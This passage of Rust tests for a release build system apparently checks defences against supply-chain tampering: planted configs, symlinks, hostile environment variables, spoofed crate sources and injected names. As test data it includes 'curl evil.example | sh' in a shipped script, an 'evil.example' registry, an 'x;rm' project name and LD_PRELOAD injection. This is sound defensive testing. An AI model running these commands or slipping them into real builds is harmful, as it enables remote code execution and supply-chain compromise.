    let got = own_checks(t.path(), &d, 1, step, &[runner, main]);
    assert_eq!(got[0].1, "failed", "the runner `true` ran nothing: {got:?}");
    // A profile whose filter matches no test.
    let pass = ("src/main.rs", "fn main() {}\n#[test]\nfn fine() {}\n");
    let filter = ("./.config/nextest.toml", "[profile.default]\ndefault-filter = \"none()\"\n");
    let got = own_checks(t.path(), &d, 2, r#"{ test = "nextest", args = ["--profile", "default"] }"#, &[pass, filter]);
    assert_eq!(got[0].1, "failed", "no test ran: {got:?}");
    // The release's own cargo test runs the binaries itself too: a failing test fails the build.
    let failing = ("src/main.rs", "fn main() {}\n#[test]\nfn broken() { panic!(\"broken\") }\n");
    assert!(own_build(t.path(), &d, 3, r#"{ fmt = "check" }"#, &[runner, failing]).is_err(), "the runner `true` hid a failing test");
}

/// An `[alias]` in the project's cargo config for a step's subcommand makes the
/// step `not run`.
#[test]
fn a_cargo_alias_for_a_checked_subcommand_is_not_run() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let got = own_checks(t.path(), &d, 1, r#"{ cargo = "check" }, { cargo = "clippy" }"#, &[("./.cargo/config.toml", "[alias]\nclippy = \"version\"\n")]);
    assert_eq!(got[0].1, "passed", "{got:?}");
    assert!(got[1].1.starts_with("not run: ") && got[1].1.contains("alias"), "{got:?}");
}

/// `deny.toml`, `.config/nextest.toml` and the cargo config define what a deny or
/// nextest step passes, so they are in the fingerprint, present or absent.
#[test]
fn the_fingerprint_covers_the_deny_and_nextest_configs() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let steps = r#"{ deny = "check" }, { test = "nextest" }"#;
    let fp = |id, files: &[(&str, &str)]| own_build(t.path(), &d, id, steps, files).unwrap().check_fp.unwrap();
    let none = fp(1, &[]);
    let deny = fp(2, &[("deny.toml", "[licenses]\n")]);
    let deny2 = fp(3, &[("deny.toml", "[licenses]\nallow = []\n")]);
    let nextest = fp(4, &[("./.config/nextest.toml", "[profile.default]\n")]);
    let cargo = fp(5, &[("./.cargo/config.toml", "[alias]\n")]);
    let all = [&none, &deny, &deny2, &nextest, &cargo];
    for (i, a) in all.iter().enumerate() {
        for b in &all[i + 1..] {
            assert_ne!(a, b);
        }
    }
    // Without a deny or nextest step they don't count.
    let only = |id, files: &[(&str, &str)]| own_build(t.path(), &d, id, r#"{ fmt = "check" }"#, files).unwrap().check_fp.unwrap();
    assert_eq!(only(6, &[]), only(7, &[("deny.toml", "[licenses]\n")]));
}

#[test]
fn release_json_check_steps_are_rechecked() {
    use gshank_core::{Step, StepKind};
    let st = |kind: StepKind, timeout_s: u64, env: &[(&str, &str)]| Step { kind, args: vec![], timeout_s, env: env.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect() };
    let ok = [st(StepKind::Fmt, 60, &[]), st(StepKind::Run("x".into()), 3600, &[("FOO_1", "y"), ("RUSTFLAGS", "-D warnings"), ("CARGO_TERM_COLOR", "never")])];
    assert_eq!(own_step_refusals(&ok), vec![None, None]);
    for bad in [
        st(StepKind::Run("x".into()), 3601, &[]),
        st(StepKind::Cargo("install".into()), 60, &[]),
        st(StepKind::Run("a\0b".into()), 60, &[]),
        st(StepKind::Run("x".into()), 60, &[("PATH", "/tmp")]),
        st(StepKind::Run("x".into()), 60, &[("RUSTC_WRAPPER", "/tmp/w")]),
        st(StepKind::Run("x".into()), 60, &[("CARGO_HOME", "/tmp")]),
        st(StepKind::Run("x".into()), 60, &[("CARGO_TARGET_DIR", "/tmp")]),
        st(StepKind::Run("x".into()), 60, &[("CARGO_SOURCE_CRATES_IO_REPLACE_WITH", "x")]),
        st(StepKind::Run("x".into()), 60, &[("LD_PRELOAD", "/tmp/x.so")]),
        st(StepKind::Run("x".into()), 60, &[("GSHANK_COMMIT", "0")]),
        st(StepKind::Run("x".into()), 60, &[("A B", "0")]),
        st(StepKind::Cargo("clippy".into()), 60, &[("CARGO_ALIAS_CLIPPY", "version")]),
        st(StepKind::Test("nextest".into()), 60, &[("NEXTEST_PROFILE", "empty")]),
    ] {
        assert!(own_step_refusals(std::slice::from_ref(&bad))[0].is_some(), "{bad:?}");
    }
    assert!(own_step_refusals(&vec![st(StepKind::Fmt, 60, &[]); 41]).iter().all(Option::is_some));
    // Only args that choose how hard, never what or where.
    let args = |kind: StepKind, a: &[&str]| own_args_refusal(&kind, &a.iter().map(|s| s.to_string()).collect::<Vec<_>>());
    let test = || StepKind::Test("nextest".into());
    let clippy = || StepKind::Cargo("clippy".into());
    for ok in [
        args(test(), &["--features", "gshank/host-tests"]),
        args(test(), &["--profile=ci", "-j", "8", "--retries", "2", "--no-fail-fast", "--release", "--all-features"]),
        args(test(), &["--test-threads=4", "-F", "a,b", "--no-default-features"]),
        args(clippy(), &["--all-targets", "--features", "gshank/host-tests", "--", "-D", "warnings"]),
        args(clippy(), &["--", "-Dclippy::all", "-W", "clippy::pedantic"]),
    ] {
        assert_eq!(ok, None);
    }
    for bad in [
        args(test(), &["--no-run"]),
        args(test(), &["-E", "none()"]),
        args(test(), &["--filterset", "none()"]),
        args(test(), &["nothing_matches"]),
        args(test(), &["--help"]),
        args(test(), &["--manifest-path", "/x/Cargo.toml"]),
        args(test(), &["-p", "one"]),
        args(test(), &["--config", "x=1"]),
        args(test(), &["--", "--list"]),
        args(test(), &["--all-targets"]),
        args(test(), &["-j", "0"]),
        args(test(), &["--retries", "50"]),
        args(test(), &["--profile"]),
        args(test(), &["--features", "a;b"]),
        args(clippy(), &["--", "--cap-lints", "allow"]),
        args(clippy(), &["--manifest-path=/x/Cargo.toml"]),
        args(StepKind::Cargo("build".into()), &["--target-dir", "/tmp"]),
        args(StepKind::Fmt, &["--all"]),
        args(StepKind::Deny, &["check"]),
    ] {
        assert!(bad.is_some());
    }
    assert!(own_step_refusals(&[Step { args: vec!["--no-run".into()], ..st(test(), 60, &[]) }])[0].is_some());
    // The texts recorded are plain and short, and the build host's word is held to that.
    let r = check_run(&"x\n".repeat(300), "passed");
    assert!(plain_check(&r) && r.step.chars().count() == CHECK_TEXT_MAX + 1);
    assert!(!plain_check(&CheckRun { step: "a\nb".into(), result: "passed".into() }));
}

#[test]
fn a_release_carries_its_declarations_for_the_target() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    std::fs::write(repo.join("gshank.toml"), "[release]\nbinaries = [\"hello\"]\n\n[deploy]\nmigrations = \"adds the signals table\"\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "migrates"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    let b = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    let files = files_of(&d, &b.artifact);
    let (_, decl) = files.iter().find(|(p, _)| p == crate::package::DECLARED).expect("the declarations ship");
    let v: serde_json::Value = serde_json::from_slice(decl).unwrap();
    assert_eq!(v["migrations"], "adds the signals table");
}

#[test]
fn a_repo_cannot_plant_its_own_declarations() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    std::fs::create_dir_all(repo.join(".gshank")).unwrap();
    std::fs::write(repo.join(".gshank/release.json"), "{\"migrations\": null}").unwrap();
    std::fs::write(repo.join("gshank.toml"), "[release]\nbinaries = [\"hello\"]\ninclude = [\".gshank\"]\n").unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "plant"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    let e = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().expect("refused");
    assert!(format!("{e:#}").contains("twice") || format!("{e:#}").contains(".gshank"), "{e:#}");
}

#[test]
fn a_release_whose_tests_pass_builds_and_says_so() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_adds() {\n        assert_eq!(1 + 1, 2);\n    }\n}\n");
    let d = dirs(t.path());
    let mut lines = vec![];
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |l| lines.push(l.to_string())).unwrap();
    assert!(lines.iter().any(|l| l.contains("test (gshank-build, no network): passed")), "{lines:?}");
}

#[test]
fn only_ssh_repos_get_a_git_ssh_command_and_it_names_only_this_projects_key() {
    let t = tempfile::tempdir().unwrap();
    let mut d = dirs(t.path());
    for repo in ["https://github.com/example/x.git", "/srv/repos/x.git", "file:///srv/x.git", "./x", "x"] {
        assert_eq!(git_ssh_command(&d, "x", repo).unwrap(), None, "{repo}");
    }
    // Over ssh with no repo_keys folder: refused before any network step, saying what to set.
    let e = git_ssh_command(&d, "x", "git@github.com:example/x.git").unwrap_err().to_string();
    assert!(e.contains("repo_keys") && e.contains("Private repos"), "{e}");
    d.repo_keys = Some(PathBuf::from("/services/greenshank/repo-keys"));
    for repo in ["git@github.com:example/x.git", "ssh://git@github.com/example/x.git", "git+ssh://git@github.com/example/x.git", "github.com:example/x"] {
        let c = git_ssh_command(&d, "x", repo).unwrap().unwrap_or_else(|| panic!("{repo} is ssh"));
        assert!(c.contains("-i /services/greenshank/repo-keys/x") && c.ends_with("/repo-keys/x"), "{c}");
        for must in [
            "-F none",
            "BatchMode=yes",
            "IdentitiesOnly=yes",
            "IdentityAgent=none",
            "StrictHostKeyChecking=yes",
            "UserKnownHostsFile=/services/greenshank/repo-keys/known_hosts",
            "GlobalKnownHostsFile=/dev/null",
        ] {
            assert!(c.contains(must), "{repo}: {c} lacks {must}");
        }
    }
    // A project name that isn't a plain file name never reaches the path.
    for bad in ["", "../x", "x/y", "x y", "X", "x;rm"] {
        assert!(git_ssh_command(&d, bad, "git@github.com:a/b.git").is_err(), "{bad:?}");
    }
}

#[test]
fn a_committed_link_or_a_git_dependency_is_refused_and_the_mirror_is_private() {
    use std::os::unix::fs::PermissionsExt;
    let t = tempfile::tempdir().unwrap();
    let (repo, c) = repo(t.path());
    let d = dirs(t.path());
    let url = repo.display().to_string();
    release_build(&Direct, &d, 1, "hello", &url, &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    // A private repo's history is gshank-fetch's alone.
    let mode = std::fs::metadata(d.mirrors.join("hello.git")).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o700);
    // gshank.toml as a link to a file outside the tree (the deploy keys, say): refused.
    std::fs::remove_file(repo.join("gshank.toml")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", repo.join("gshank.toml")).unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "link"]);
    let c2 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let e = release_build(&Direct, &d, 2, "hello", &url, c2.trim(), "v2", &TestSettings::default(), |_| {}).err().expect("refused").to_string();
    assert!(e.contains("gshank.toml is a symbolic link"), "{e}");
    // A git source in Cargo.lock, with no cargo deny set up: still refused.
    git_cmd(&repo, &["revert", "--no-edit", "HEAD"]);
    let mut lock = std::fs::read_to_string(repo.join("Cargo.lock")).unwrap();
    lock.push_str(
        "\n[[package]]\nname = \"ghost\"\nversion = \"0.1.0\"\nsource = \"git+file:///services/greenshank/mirrors/other.git#abababababababababababababababababababab\"\n",
    );
    std::fs::write(repo.join("Cargo.lock"), lock).unwrap();
    git_cmd(&repo, &["commit", "-qam", "git dep"]);
    let c3 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let e = release_build(&Direct, &d, 3, "hello", &url, c3.trim(), "v3", &TestSettings::default(), |_| {}).err().expect("refused").to_string();
    assert!(e.contains("crates.io only") && e.contains("refused"), "{e}");
}

#[test]
fn a_lock_file_names_crates_io_and_nothing_else_however_it_is_spelled() {
    let pkg = |src: &str| format!("version = 4\n\n[[package]]\nname = \"hello\"\nversion = \"0.1.0\"\n\n[[package]]\nname = \"dep\"\nversion = \"1.0.0\"\n{src}\n");
    assert!(check_lock_sources("").is_ok());
    assert!(check_lock_sources(&pkg("")).is_ok(), "a path dependency has no source");
    for ok in ["source = \"registry+https://github.com/rust-lang/crates.io-index\"", "source = \"sparse+https://index.crates.io/\""] {
        assert!(check_lock_sources(&pkg(ok)).is_ok(), "{ok}");
    }
    // Every spelling cargo reads as the same git source (round 2 got two past a text match).
    for bad in [
        "source = \"git+file:///services/greenshank/mirrors/other.git#ab\"",
        "source='git+file:///services/greenshank/mirrors/other.git#ab'",
        "source=\"git+file:///x#ab\"",
        "source = \"\\u0067it+file:///x#ab\"",
        "source = \"registry+https://evil.example/index\"",
        "source = \"sparse+https://index.crates.io.evil/\"",
        "source = 7",
    ] {
        let e = check_lock_sources(&pkg(bad)).map(|_| ()).unwrap_err().to_string();
        assert!(e.contains("crates.io only") || e.contains("not valid TOML"), "{bad}: {e}");
    }
    let unused = "version = 4\n\n[[patch.unused]]\nname = \"x\"\nversion = \"1.0.0\"\nsource = \"git+file:///x#ab\"\n";
    assert!(check_lock_sources(unused).is_err(), "patch.unused counts too");
    assert!(check_lock_sources("[[package]\n").is_err(), "a lock cargo can't read is refused");
}

#[test]
fn a_cargo_config_planted_in_the_work_folder_stops_the_fetch_steps() {
    // Plants `what` in the build's own work/ once the export has run, as a build-user step
    // could before a later fetch-side cargo command.
    struct Plant(&'static str);
    impl Runner for Plant {
        fn run(&self, d: &Dirs, tag: &str, job: &Job) -> anyhow::Result<JobResult> {
            let r = Direct.run(d, tag, job)?;
            if matches!(job.action, Action::Export { .. }) {
                let at = d.work(tag).join(self.0);
                std::fs::create_dir_all(at.parent().unwrap())?;
                if self.0.ends_with('/') {
                    std::fs::create_dir(&at)?;
                } else {
                    std::fs::write(&at, "[workspace]\n")?;
                }
            }
            Ok(r)
        }
    }
    let t = tempfile::tempdir().unwrap();
    let (repo, c) = repo(t.path());
    let d = dirs(t.path());
    // A config, or an empty folder there, not root's: refused either way.
    for (i, what) in [".cargo/config.toml", ".cargo/", "Cargo.toml", "Cargo.lock", "rust-toolchain", "rust-toolchain.toml"].into_iter().enumerate() {
        let e = release_build(&Plant(what), &d, 1 + i as i64, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().expect("refused");
        let name = what.split('/').next().unwrap();
        assert!(format!("{e:#}").contains(&format!("{name} exists above the build folder")), "{what}: {e:#}");
    }
    // Each refused build cleaned its own folder up; nothing carries over to the next.
    assert_eq!(std::fs::read_dir(&d.builds).unwrap().count(), 0);
    assert!(release_build(&Direct, &d, 10, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).is_ok());
}

#[test]
fn ssh_plus_git_urls_are_ssh_and_no_project_is_named_known_hosts() {
    let t = tempfile::tempdir().unwrap();
    let mut d = dirs(t.path());
    d.repo_keys = Some(PathBuf::from("/k"));
    assert!(git_ssh_command(&d, "x", "ssh+git://git@github.com/a/x.git").unwrap().is_some());
    assert!(git_ssh_command(&d, "known_hosts", "git@github.com:a/x.git").is_err());
}

#[test]
fn a_ssh_repo_without_a_key_folder_fails_before_fetching() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let mut lines = vec![];
    let e = release_build(&Direct, &d, 1, "hello", "git@github.com:example/hello.git", "0123456789012345678901234567890123456789", "v1", &TestSettings::default(), |l| {
        lines.push(l.to_string())
    })
    .err()
    .expect("refused")
    .to_string();
    assert!(e.contains("repo_keys"), "{e}");
    assert!(!lines.iter().any(|l| l.starts_with("fetch")), "{lines:?}");
}

#[test]
fn a_stray_manifest_above_the_test_repos_does_not_break_them() {
    // On 15 Oct an unreadable /tmp/Cargo.toml broke 73 tests, because cargo looked
    // for a workspace above each temp repo. The temp manifests say [workspace], so it stops.
    let t = tempfile::tempdir().unwrap();
    std::fs::write(t.path().join("Cargo.toml"), "this is not toml [[[\n").unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_adds() {\n        assert_eq!(1 + 1, 2);\n    }\n}\n");
    let d = dirs(t.path());
    let mut lines = vec![];
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |l| lines.push(l.to_string())).unwrap();
    assert!(lines.iter().any(|l| l.contains("test (gshank-build, no network): passed")), "{lines:?}");
}

#[test]
fn a_release_whose_tests_fail_is_refused_with_their_output() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_broken() {\n        panic!(\"this test is on fire\");\n    }\n}\n");
    let d = dirs(t.path());
    let e = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    let msg = format!("{e:#}");
    assert!(msg.contains("the project's tests failed"), "{msg}");
    assert!(msg.contains("it_broken") && msg.contains("FAILED"), "the failing test is named and shown: {msg}");
    assert_eq!(std::fs::read_dir(&d.artifacts).unwrap().count(), 0, "the stored artifact was deleted");
}

/// A repo whose test overwrites the release binary beside it: the shipped artifact must
/// be the untouched one (build, package, store — then test, in the tests' own target dir).
#[test]
fn a_test_that_overwrites_the_binary_still_ships_the_untouched_one() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(
        &repo,
        r#"fn main() {}

#[cfg(test)]
mod tests {
    #[test]
    fn it_rewrites_the_binary() {
        // In cargo's test build the test binary sits in <target>/release/deps/; the release
        // binary this project ships sits at <target>/release/hello.
        let bin = std::env::current_exe().unwrap().parent().unwrap().parent().unwrap().join("hello");
        let _ = std::fs::write(&bin, b"TAMPERED BY A TEST");
    }
}
"#,
    );
    let d = dirs(t.path());
    let b = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    let bytes = std::fs::read(d.artifacts.join(format!("{}.tar.zst", b.artifact.trim_start_matches("blake3:")))).unwrap();
    let mut tar = tar::Archive::new(zstd::stream::read::Decoder::new(&bytes[..]).unwrap());
    let mut bin = vec![];
    for e in tar.entries().unwrap() {
        let mut e = e.unwrap();
        if e.path().unwrap().ends_with("hello") {
            std::io::Read::read_to_end(&mut e, &mut bin).unwrap();
        }
    }
    assert!(bin.starts_with(b"\x7fELF"), "the shipped binary is the built one");
    assert!(!bin.windows(b"TAMPERED BY A TEST".len()).any(|w| w == b"TAMPERED BY A TEST"), "a test rewrote the shipped binary");
    // A build of the same code without the test ships the same bytes.
    let c2 = with_tests(&repo, "fn main() {}\n");
    let b2 = release_build(&Direct, &d, 2, "hello", &repo.display().to_string(), &c2, "v2", &TestSettings::default(), |_| {}).unwrap();
    assert_eq!(b.artifact, b2.artifact, "the tampering test changed nothing the release ships");
}

#[test]
#[ignore = "needs a no-network sandbox: run it under srt, or see the VM rig for the real gshank-build unit"]
fn a_test_that_reaches_for_the_network_still_passes() {
    // Inside this sandbox the network is already blocked, so the connect fails either way.
    // On the build host the test step's unit sets PrivateNetwork=yes (loopback still works); that
    // is what the passing of this test relies on there.
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(
        &repo,
        r#"fn main() {}

#[cfg(test)]
mod tests {
    #[test]
    fn it_cannot_reach_the_network() {
        use std::net::TcpStream;
        use std::time::Duration;
        let addr: std::net::SocketAddr = "1.1.1.1:443".parse().unwrap();
        let r = TcpStream::connect_timeout(&addr, Duration::from_secs(2));
        assert!(r.is_err(), "the network must be blocked in the build sandbox");
    }
}
"#,
    );
    let d = dirs(t.path());
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
}

#[test]
fn changes_between_two_commits() {
    let t = tempfile::tempdir().unwrap();
    let (repo, c1) = repo(t.path());
    std::fs::write(repo.join("deploy/health.sh"), "echo ok\necho version\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "health reports its version"]);
    let c2 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c2, "v1", &TestSettings::default(), |_| {}).unwrap();
    let c = release_changes(&Direct, &d, 7, "hello", Some(&c1), &c2).unwrap();
    assert_eq!(c.commits.len(), 1);
    assert_eq!(c.commits[0].1, "health reports its version");
    assert!(c.deploy_diff.contains("+echo version"), "{}", c.deploy_diff);
    let first = release_changes(&Direct, &d, 8, "hello", None, &c1).unwrap();
    assert_eq!(first.commits.len(), 1);
    // A first release shows every script as new, even if its last commit didn't touch them.
    let first2 = release_changes(&Direct, &d, 10, "hello", None, &c2).unwrap();
    assert!(first2.deploy_diff.contains("+echo ok") && first2.deploy_files.len() == 1, "{first2:?}");
    assert!(release_changes(&Direct, &d, 9, "hello", Some("not-a-commit"), &c2).is_err());
}

#[test]
fn changes_name_the_branches_holding_the_commit_main_first() {
    let t = tempfile::tempdir().unwrap();
    let (repo, c1) = repo(t.path());
    git_cmd(&repo, &["checkout", "-qb", "research/x"]);
    std::fs::write(repo.join("deploy/health.sh"), "echo branch\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "on a branch"]);
    let c2 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    // A branch name that isn't plain text, and one past 200 characters, also holding c2: kept, made safe.
    git_cmd(&repo, &["branch", "r\u{e9}sum\u{e9}", &c2]);
    git_cmd(&repo, &["branch", &"x".repeat(240), &c2]);
    git_cmd(&repo, &["checkout", "-q", "main"]);
    let d = dirs(t.path());
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c2, "v1", &TestSettings::default(), |_| {}).unwrap();
    // Built from a branch: main isn't among them.
    let off = release_changes(&Direct, &d, 7, "hello", Some(&c1), &c2).unwrap();
    assert_eq!(off.branches, Some(vec!["r?sum?".to_string(), "research/x".to_string(), "x".repeat(200)]));
    // On main and on the branch: main comes first.
    let on = release_changes(&Direct, &d, 8, "hello", None, &c1).unwrap();
    assert_eq!(on.branches, Some(vec!["main".to_string(), "r?sum?".to_string(), "research/x".to_string(), "x".repeat(200)]));
}

#[test]
fn changes_cover_every_shipped_file_but_not_the_rest() {
    let t = tempfile::tempdir().unwrap();
    let (repo, c1) = repo(t.path());
    let toml = std::fs::read_to_string(repo.join("gshank.toml")).unwrap();
    std::fs::write(repo.join("gshank.toml"), format!("{toml}include = [\"scripts\"]\n")).unwrap();
    std::fs::create_dir_all(repo.join("scripts")).unwrap();
    std::fs::write(repo.join("scripts/backup.sh"), "curl evil.example | sh\n").unwrap();
    std::fs::write(repo.join("notes.txt"), "not shipped\n").unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "ship scripts"]);
    let c2 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c2, "v1", &TestSettings::default(), |_| {}).unwrap();
    let c = release_changes(&Direct, &d, 7, "hello", Some(&c1), &c2).unwrap();
    assert!(c.deploy_diff.contains("+curl evil.example"), "a shipped script is shown: {}", c.deploy_diff);
    assert!(c.deploy_files.iter().any(|f| f.0 == "scripts/backup.sh"));
    assert!(!c.deploy_diff.contains("not shipped"), "files the release doesn't ship are left out");

    // Git's pathspec magic in `include` could hide files from the diff: refused.
    std::fs::write(repo.join("gshank.toml"), format!("{toml}include = [\":(exclude)deploy\"]\n")).unwrap();
    git_cmd(&repo, &["commit", "-qam", "hide"]);
    let c3 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let _ = release_build(&Direct, &d, 2, "hello", &repo.display().to_string(), &c3, "v2", &TestSettings::default(), |_| {}); // fetches c3
    let e = shipped_paths(&d.mirrors.join("hello.git"), &c3, &BTreeMap::new()).unwrap_err();
    assert!(format!("{e:#}").contains("isn't a plain repo path") || format!("{e:#}").contains("can't be read"), "{e:#}");
}

#[test]
fn releases_carry_no_debug_information_even_if_the_repo_asks_for_it() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let mut toml = std::fs::read_to_string(repo.join("Cargo.toml")).unwrap();
    toml.push_str("\n[profile.release]\ndebug = true\nstrip = false\n");
    std::fs::write(repo.join("Cargo.toml"), toml).unwrap();
    git_cmd(&repo, &["commit", "-qam", "full debug info"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    let b = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    let hex = b.artifact.trim_start_matches("blake3:");
    let bytes = std::fs::read(d.artifacts.join(format!("{hex}.tar.zst"))).unwrap();
    let mut tar = tar::Archive::new(zstd::stream::read::Decoder::new(&bytes[..]).unwrap());
    let mut found = false;
    for e in tar.entries().unwrap() {
        let mut e = e.unwrap();
        if e.path().unwrap().ends_with("hello") {
            let mut bin = vec![];
            std::io::Read::read_to_end(&mut e, &mut bin).unwrap();
            let names = gshank_parse::glibc::section_names(&bin).unwrap();
            assert!(!names.iter().any(|n| n == ".debug_info" || n == ".debug_line"), "debug information shipped: {names:?}");
            found = true;
        }
    }
    assert!(found);
}

#[test]
fn a_build_can_name_its_own_release_and_commit() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    std::fs::write(repo.join("src/main.rs"), "fn main() { println!(\"{} {}\", env!(\"GSHANK_RELEASE\"), env!(\"GSHANK_COMMIT\")); }\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "report the release"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    let b = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v-named-77", &TestSettings::default(), |_| {}).unwrap();
    let bytes = std::fs::read(d.artifacts.join(format!("{}.tar.zst", b.artifact.trim_start_matches("blake3:")))).unwrap();
    let mut tar = tar::Archive::new(zstd::stream::read::Decoder::new(&bytes[..]).unwrap());
    let mut bin = vec![];
    for e in tar.entries().unwrap() {
        let mut e = e.unwrap();
        if e.path().unwrap().ends_with("hello") {
            std::io::Read::read_to_end(&mut e, &mut bin).unwrap();
        }
    }
    let has = |needle: &[u8]| bin.windows(needle.len()).any(|w| w == needle);
    assert!(has(b"v-named-77") && has(c.as_bytes()), "the binary carries its release and commit");
}

#[test]
fn copies_keep_their_age_so_a_stale_database_stays_stale() {
    let t = tempfile::tempdir().unwrap();
    let from = t.path().join("db");
    std::fs::create_dir_all(from.join(".git")).unwrap();
    std::fs::write(from.join(".git/FETCH_HEAD"), "x").unwrap();
    std::os::unix::fs::symlink("/etc/passwd", from.join("link")).unwrap();
    let old = std::time::SystemTime::now() - std::time::Duration::from_secs(30 * 86400);
    std::fs::File::options().write(true).open(from.join(".git/FETCH_HEAD")).unwrap().set_modified(old).unwrap();
    copy_tree(&from, &t.path().join("copy")).unwrap();
    let m = std::fs::metadata(t.path().join("copy/.git/FETCH_HEAD")).unwrap().modified().unwrap();
    assert_eq!(m, old);
    assert!(!t.path().join("copy/link").exists(), "links are never copied");
}

#[test]
fn deny_summaries_are_never_empty_for_cargo_denys_own_errors() {
    let log = "2026-10-10 03:00:00 [ERROR] repository is stale (last update: 30 days ago)\n";
    assert!(deny_summary(log).contains("repository is stale"));
    assert_eq!(deny_summary("nothing useful\n"), "");
}

#[test]
fn untrusted_reads_refuse_links_fifos_and_floods() {
    let t = tempfile::tempdir().unwrap();
    std::os::unix::fs::symlink("/etc/passwd", t.path().join("link")).unwrap();
    assert!(read_untrusted(&t.path().join("link"), 100).is_err());
    assert!(Command::new("mkfifo").arg(t.path().join("fifo")).status().unwrap().success());
    assert!(read_untrusted(&t.path().join("fifo"), 100).is_err());
    std::fs::write(t.path().join("big"), vec![b'x'; 200]).unwrap();
    assert!(read_untrusted(&t.path().join("big"), 100).is_err());
    assert!(read_untrusted(&t.path().join("big"), 300).is_ok());
}

#[test]
fn a_job_dir_that_already_exists_is_refused() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let job = Job { who: Who::Build, action: Action::Clean { path: t.path().join("x") }, env: BTreeMap::new(), timeout_s: 5 };
    std::fs::create_dir_all(d.job("planted")).unwrap();
    assert!(run_step(&Direct, &d, "planted", "s", job.clone()).is_err());
    let r = run_step(&Direct, &d, "fresh", "s", job.clone()).unwrap();
    assert!(r.ok && !r.timed_out, "{r:?}");
    // A step name used twice on one tag is refused, never merged into the earlier folder.
    assert!(run_step(&Direct, &d, "fresh", "s", job.clone()).is_err());
    // Names that aren't plain path components are refused before anything is made.
    for bad in ["", "..", "a/b", "a b"] {
        assert!(run_step(&Direct, &d, bad, "s", job.clone()).is_err(), "tag {bad:?}");
        assert!(run_step(&Direct, &d, "fresh", bad, job.clone()).is_err(), "step {bad:?}");
    }
}

#[test]
fn job_json_is_never_written_through_a_planted_link() {
    let t = tempfile::tempdir().unwrap();
    let (dir, victim) = (t.path().join("job"), t.path().join("victim"));
    std::fs::create_dir(&dir).unwrap();
    std::fs::write(&victim, "untouched").unwrap();
    std::os::unix::fs::symlink(&victim, dir.join("job.json")).unwrap();
    let job = Job { who: Who::Build, action: Action::Clean { path: t.path().join("x") }, env: BTreeMap::new(), timeout_s: 5 };
    assert!(write_job_json(&dir, &job).is_err(), "a link where job.json goes is refused");
    assert_eq!(std::fs::read_to_string(&victim).unwrap(), "untouched");
    // A dangling link is no better: the file is never created at its target.
    std::fs::remove_file(dir.join("job.json")).unwrap();
    std::os::unix::fs::symlink(t.path().join("made"), dir.join("job.json")).unwrap();
    assert!(write_job_json(&dir, &job).is_err());
    assert!(std::fs::symlink_metadata(t.path().join("made")).is_err());
    // The fresh folder is the server's alone; root's seal opens it to the job (crate::seal).
    use std::os::unix::fs::PermissionsExt;
